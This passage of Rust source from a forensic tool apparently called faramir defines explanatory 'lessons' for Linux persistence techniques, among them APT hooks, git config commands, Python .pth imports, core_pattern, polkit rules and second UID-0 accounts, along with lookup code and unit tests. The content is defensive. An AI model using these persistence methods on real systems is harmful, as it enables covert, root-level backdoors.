        "Commands added to one of those blocks, or a new file in /etc/logrotate.d.",
        "When logrotate runs (daily) and the log is due for rotation, as root.",
        "Commands that do more than signal or restart the service the log belongs to.",
    )),
    ("apt:package_hook", l(
        "Hook of the APT package manager",
        "T1546.016",
        "The package manager can run commands before and after it works: before an update, after installing a package.",
        "The files of /etc/apt/apt.conf.d: `APT::Update::Pre-Invoke`, `Post-Invoke`, `DPkg::Pre-Install-Pkgs`, `DPkg::Post-Invoke`.",
        "A file with one of those lines and a command.",
        "Each time `apt` updates or installs: by hand, or from the daily unattended upgrade. As root.",
        "A hook no package owns, and a command that downloads or runs something outside the system folders.",
    )),
    ("pkg:plugin", l(
        "dnf or yum plugin",
        "T1546.016",
        "dnf and yum load Python plugins each time they run.",
        "The `dnf-plugins` and `yum-plugins` folders, and their configuration in /etc/dnf/plugins and /etc/yum/pluginconf.d.",
        "A Python file dropped in the plugin folder, enabled in its configuration.",
        "Each time the package manager runs, as root.",
        "A plugin no package owns.",
    )),
    ("git:hook", l(
        "Hook of a git repository",
        "T1546",
        "A repository can run scripts when something is done to it: before a commit, after a checkout, after a merge.",
        "The `hooks` folder of each repository (`.git/hooks`), or the folder `core.hooksPath` names.",
        "An executable script named after the event (`post-checkout`, `pre-commit`).",
        "Each time somebody runs that git operation in the repository, as that user: on a build server, as the build account.",
        "A hook that is not one of git's samples and that the project does not explain.",
    )),
    ("git:config_command", l(
        "git setting that runs a program",
        "T1546",
        "Several settings of git name a program for git to run: an editor, a pager, an SSH command, a credential helper, an alias that starts with `!`.",
        "~/.gitconfig, /etc/gitconfig and the `.git/config` of each repository.",
        "One of those keys set to a command: `core.sshCommand`, `core.fsmonitor`, `core.pager`, an `alias.x = !command`.",
        "Each time git does what the key is for, as the user who runs git.",
        "A command that is not a known tool, above all in the configuration of a repository that was cloned.",
    )),
    ("python:pth_import", l(
        "Python .pth file",
        "T1546",
        "Python reads the `.pth` files of its packages folder each time it starts. They are meant to add folders to its path, but a line that starts with `import` is run as code.",
        "The `site-packages` and `dist-packages` folders of each Python.",
        "A `.pth` file with a line such as `import os; os.system(…)`.",
        "Each time that Python starts, in every script and tool written in Python, as whoever runs it.",
        "An `import` line that does anything but set up a package, in a file no package owns.",
    )),
    ("sysctl:core_pattern", l(
        "core_pattern piped to a program",
        "T1546",
        "The kernel can hand the memory dump of a crashed program to another program: `core_pattern` starting with `|` names it.",
        "/etc/sysctl.conf and /etc/sysctl.d: `kernel.core_pattern`.",
        "The setting pointed at a program of the attacker.",
        "Each time any program crashes, started by the kernel as root.",
        "A handler other than the system's crash collector (`systemd-coredump`, `apport`, `abrt`).",
    )),
    ("sysctl:kernel_helper", l(
        "Kernel helper program",
        "T1546",
        "The kernel starts helper programs of its own: one to load modules (`kernel.modprobe`), one, on old systems, for device events (`kernel.hotplug`). Their paths are settings.",
        "/etc/sysctl.conf and /etc/sysctl.d.",
        "The setting pointed at another program.",
        "Each time the kernel needs the helper, as root.",
        "Any value other than the system's (`/sbin/modprobe`).",
    )),
    ("polkit:rule_yes", l(
        "polkit rule that says yes",
        "T1548",
        "polkit decides whether a user may do something reserved to administrators (install software, manage services). Its rules can answer yes with no password.",
        "/etc/polkit-1/rules.d and /usr/share/polkit-1/rules.d (`.rules`), /etc/polkit-1/localauthority (`.pkla`).",
        "A rule that returns `polkit.Result.YES` for an action or for a user.",
        "It runs nothing by itself: it lets that user do the action without authenticating.",
        "A rule made on the machine that says yes to everything or to a non-administrator.",
    )),
    ("account:uid_zero", l(
        "Second account with UID 0",
        "T1136.001",
        "The system knows root by its number, 0, not by its name. Any account with that number is root.",
        "/etc/passwd.",
        "A new account created or an existing one edited so its third field is 0.",
        "It runs nothing: whoever logs on as that account is root, and tools that look for the name `root` miss it.",
        "Any account other than `root` with UID 0.",
    )),
    ("initramfs:", l(
        "Script or file inside the initramfs",
        "T1542",
        "The initramfs is a small system the kernel unpacks into memory and runs before the real disk is mounted. Its scripts run before anything the disk holds, and few tools look inside it.",
        "/boot/initrd.img-<version> or /boot/initramfs-<version>.img: the hooks of initramfs-tools or of dracut, and the files packed with them.",
        "A script added to the archive, a library in its `ld.so.preload`, or a second archive appended to the image, whose files replace those of the first.",
        "At every boot, as root, before the root file system is mounted.",
        "A script the distribution does not ship, a preload library, and a file present twice with different contents.",
    )),
    ("browser:", l(
        "Browser extension",
        "T1176",
        "An extension is code the browser runs inside itself: it can read and change the pages the user visits.",
        "The profile of each browser under the home of the user, and the policy files that force extensions (/etc/opt/chrome/policies, /etc/chromium/policies).",
        "An extension installed from the store, loaded from a folder, or forced by a policy file.",
        "Each time the browser starts, inside it, as the user.",
        "Where it came from, when it was installed, and permissions over every site.",
    )),
    ("process:", l(
        "Suspicious running process",
        "T1036",
        "Not a way of persisting but a sign of something running: a process whose program file has been deleted from disk, or that runs from a temporary folder.",
        "The live state collected from the machine (/proc).",
        "Malware often deletes its own file once it is running, or is dropped and run from /tmp or /dev/shm.",
        "It was running when the evidence was collected.",
        "What the process is, who started it, and what brought it back after the last reboot: look for the entry that starts it.",
    )),
    ("file", l(
        "File of the persistence surface, deleted or changed",
        "",
        "A file in one of the places Linux persistence lives (cron, systemd, the shell start-up files, SSH) that is no longer there, or that was different before: recovered from the journal of the file system or from an earlier version.",
        "The journal of the ext4 file system, or a snapshot.",
        "Nobody sets it: it is what is left when a file is deleted or rewritten.",
        "It does not run any more as it was.",
        "What the file was, in which folder, and when it was deleted: a unit or a cron file created and removed within the incident is cleaning up.",
    )),
];

/// What a lesson says when faramir has no lesson for the artifact.
const UNKNOWN: Lesson = l(
    "Persistence entry",
    "",
    "Something configured to run on its own, without anybody starting it: at boot, at logon, on a schedule or when something else happens.",
    "Where the row says it was read from.",
    "By writing the command the row shows in that place.",
    "On its own, when the system reaches that place.",
    "What it runs, from which folder, as whom, and when it was written.",
);

/// The words an artifact carries that say how the entry was found, not what it is.
const FOUND: [&str; 6] = ["carved", "deleted", "removed_since_vss", "previous_version", "logged", "persistence"];

/// The lesson for an artifact as the timeline names it
/// (`windows:persistence:deleted:windows_service`, `linux:cron:user_spool`),
/// or for a technique by its name in words (`windows service`, `Registry Run
/// Key`). `None` when faramir has no lesson of its own for it.
pub fn find(name: &str) -> Option<Lesson> {
    let lower = name.trim().to_lowercase();
    let mut parts: Vec<&str> = lower.split(':').collect();
    let system = match parts.first() {
        Some(&"windows") | Some(&"linux") => Some(parts.remove(0)),
        _ => None,
    };
    parts.retain(|p| !FOUND.contains(p));
    let rest = parts.join(":");
    if system != Some("linux") {
        // a Windows technique: by its name in the artifact column, or in words
        let asked = crate::windows::technique_slug(&rest);
        let spaced = rest.replace(' ', "_");
        if let Some(id) = TechniqueId::ALL.iter().find(|t| {
            let slug = crate::windows::technique_slug(t.label());
            slug == asked || slug == spaced || slug.trim_matches('_') == asked.trim_matches('_')
        }) {
            return Some(windows(*id));
        }
        // the tasks read from their XML are tasks
        if asked.starts_with("scheduled_task") {
            return Some(windows(TechniqueId::ScheduledTasks));
        }
        if system == Some("windows") {
            return None;
        }
    }
    // `cron · user spool`, as the window writes a Linux technique, is `cron:user_spool`
    let key = rest.replace(" · ", ":").replace(' ', "_");
    LINUX.iter().find(|(k, _)| *k == key).or_else(|| LINUX.iter().find(|(k, _)| k.ends_with(':') && (key.starts_with(k) || k.trim_end_matches(':') == key))).map(|(_, lesson)| *lesson)
}

/// The lesson for an artifact, and a general one when faramir has none of its own.
pub fn of(artifact: &str) -> Lesson {
    find(artifact).unwrap_or(UNKNOWN)
}

/// What the `state` column of a row means, for somebody who reads it for the first time.
pub fn found(state: &str) -> &'static str {
    match state {
        "live" => "It is on the system as the evidence shows it: it would run again.",
        "deleted" => "It had been deleted when the evidence was taken: recovered from space the system had freed and not yet reused. It no longer runs, and it says what did.",
        "carved" => "It is in no file the system knows of any more: found by reading the raw bytes of the disk. It is older than what the live system has, or was removed with it.",
        "carved_deleted" => "Found in the raw bytes of the disk, and already deleted there: the oldest and least complete trace there is.",
        "removed_since_vss" => "A shadow copy of the volume still has it and the live system does not: it was removed after that copy was made.",
        "previous_version" => "An earlier version of the same entry, kept by a shadow copy, a journal or a transaction log: what it was before it was changed.",
        "logged" => "The system no longer has it, and its event logs recorded that it was installed or created.",
        _ => "How the entry was obtained from the evidence.",
    }
}

/// The lesson as text, for a terminal: `faramir --explain`.
pub fn text(lesson: &Lesson) -> String {
    let mut out = String::new();
    out.push_str(lesson.title);
    if !lesson.mitre.is_empty() {
        out.push_str(&format!("  ({})", lesson.mitre));
    }
    out.push('\n');
    let (simple, example) = plain(lesson);
    for (name, value) in [("In short", simple), ("An example", example), ("What it is", lesson.what), ("Where", lesson.place), ("How it is set", lesson.set), ("When it runs", lesson.runs), ("What to look at", lesson.look)] {
        out.push_str(&format!("\n{name}\n  {value}\n"));
    }
    out
}

/// Every technique that has a lesson, as `--explain list` prints them: the
/// name to ask by and the title.
pub fn all() -> Vec<(String, &'static str)> {
    let mut out: Vec<(String, &'static str)> = TechniqueId::ALL.iter().map(|t| (crate::windows::technique_slug(t.label()), windows(*t).title)).collect();
    out.extend(LINUX.iter().map(|(k, lesson)| (format!("linux:{}", k.trim_end_matches(':')), lesson.title)));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every Windows technique has a lesson with every part written, and is
    /// found by the name the timeline gives it and by its name in words.
    #[test]
    fn every_windows_technique_is_explained_and_found_by_its_names() {
        for t in TechniqueId::ALL {
            let lesson = windows(t);
            for (part, text) in [("title", lesson.title), ("what", lesson.what), ("place", lesson.place), ("set", lesson.set), ("runs", lesson.runs), ("look", lesson.look)] {
                assert!(text.len() > 8, "{}: {part} is not written", t.label());
                assert!(!text.contains("  ") && text.trim() == text, "{}: {part} has stray spaces", t.label());
            }
            let slug = crate::windows::technique_slug(t.label());
            assert_eq!(find(&format!("windows:persistence:{slug}")), Some(lesson), "{slug}");
            assert_eq!(find(&format!("windows:persistence:carved:deleted:{slug}")), Some(lesson), "carved {slug}");
            assert_eq!(find(&slug.replace('_', " ")), Some(lesson), "{slug} in words");
            assert_eq!(find(t.label()), Some(lesson), "{}", t.label());
        }
        assert_eq!(find("windows:persistence:scheduled_task__xml_").unwrap().title, "Scheduled task");
        assert_eq!(find("scheduled task xml").unwrap().title, "Scheduled task");
        assert_eq!(find("windows:persistence:logged:windows_service").unwrap().title, "Windows service");
    }

    /// The Linux artifacts faramir writes each have a lesson of their own,
    /// however the entry was found and however the window writes the name.
    #[test]
    fn the_linux_artifacts_are_explained() {
        for artifact in [
            "linux:account:uid_zero", "linux:anacron:job", "linux:apt:package_hook", "linux:at:job", "linux:boot:init_override", "linux:boot:rc_local",
            "linux:browser:extension", "linux:browser:extension_forced", "linux:cron:periodic:cron.daily", "linux:cron:periodic:daily", "linux:cron:system_job",
            "linux:cron:user_spool", "linux:deleted:cron:system_job", "linux:deleted:file", "linux:git:config_command", "linux:git:hook", "linux:initramfs:file_replaced",
            "linux:initramfs:preload", "linux:initramfs:script", "linux:kernel:module_load", "linux:ld:library_path", "linux:logrotate:script",
            "linux:modprobe:install_command", "linux:motd:script", "linux:network:hook_script", "linux:pam:custom_module_path", "linux:pam:exec_backdoor",
            "linux:pam:permit_bypass", "linux:pkg:plugin", "linux:polkit:rule_yes", "linux:previous_version:file", "linux:previous_version:sudoers:nopasswd",
            "linux:process:deleted_binary_in_memory", "linux:process:temp_path_execution", "linux:python:pth_import", "linux:rootkit:ld_so_preload", "linux:shell:bashrc",
            "linux:shell:profile", "linux:shell:profile_d", "linux:ssh:authorized_key", "linux:ssh:authorized_keys_command", "linux:ssh:force_command", "linux:ssh:rc_script",
            "linux:sudoers:defaults_override", "linux:sudoers:nopasswd", "linux:sysctl:core_pattern", "linux:sysctl:kernel_helper", "linux:systemd:generator",
            "linux:systemd:path", "linux:systemd:service", "linux:systemd:socket", "linux:systemd:timer", "linux:sysv:init_script", "linux:udev:run_action",
            "linux:x11:session_script", "linux:xdg:autostart",
        ] {
            assert!(find(artifact).is_some(), "{artifact} has no lesson");
        }
        assert_eq!(find("linux:cron:user_spool").unwrap().title, "Cron job of a user");
        assert_eq!(find("cron · user spool"), find("linux:cron:user_spool"), "as the window writes it");
        assert_eq!(find("linux:deleted:cron:system_job"), find("linux:cron:system_job"));
        assert_eq!(find("linux:previous_version:sysv:init_script").unwrap().title, "SysV init script");
        for (key, lesson) in LINUX {
            for text in [lesson.title, lesson.what, lesson.place, lesson.set, lesson.runs, lesson.look] {
                assert!(text.len() > 8 && !text.contains("  ") && text.trim() == text, "{key}: {text:?}");
            }
        }
    }

    /// Every lesson is also told in short and has an example, and
    /// nothing is told in short that is not a lesson.
    #[test]
    fn every_lesson_is_told_in_plain_words_with_an_example() {
        let mut lessons: Vec<Lesson> = TechniqueId::ALL.iter().map(|t| windows(*t)).collect();
        lessons.extend(LINUX.iter().map(|(_, lesson)| *lesson));
        lessons.push(UNKNOWN);
        for lesson in &lessons {
            let (simple, example) = plain(lesson);
            assert!(simple.len() > 40, "{}: not told in short", lesson.title);
            assert!(example.len() > 40, "{}: no example", lesson.title);
            for text in [simple, example] {
                assert!(!text.contains("  ") && text.trim() == text && text.ends_with(['.', '"']), "{}: {text:?}", lesson.title);
            }
        }
        for (title, _, _) in plain_words::PLAIN {
            assert!(lessons.iter().any(|l| l.title == *title), "{title} is told in short and is no lesson");
            assert_eq!(plain_words::PLAIN.iter().filter(|p| p.0 == *title).count(), 1, "{title} is told twice");
        }
    }

    /// What faramir has no lesson for is said so, and still explained in general.
    #[test]
    fn an_artifact_with_no_lesson_gets_the_general_one() {
        assert_eq!(find("windows:persistence:something_new"), None);
        assert_eq!(find("linux:nothing:known"), None);
        assert_eq!(of("linux:nothing:known"), UNKNOWN);
        assert_eq!(find(""), None);
    }

    /// The states of a row are each explained, and the text of a lesson has its five parts.
    #[test]
    fn states_and_the_text_of_a_lesson() {
        for state in ["live", "deleted", "carved", "carved_deleted", "removed_since_vss", "previous_version", "logged"] {
            assert_ne!(found(state), found("?"), "{state}");
        }
        let t = text(&windows(TechniqueId::WindowsServices));
        assert!(t.starts_with("Windows service  (T1543.003)\n"), "{t}");
        for part in ["In short", "An example", "What it is", "Where", "How it is set", "When it runs", "What to look at"] {
            assert!(t.contains(&format!("\n{part}\n  ")), "{part}");
        }
        assert!(t.find("In short").unwrap() < t.find("What it is").unwrap(), "the short telling comes first");
        let names = all();
        assert!(names.len() >= 73 + 40);
        for (name, _) in &names {
            assert!(find(name).is_some(), "{name} is listed and not found");
        }
    }
}
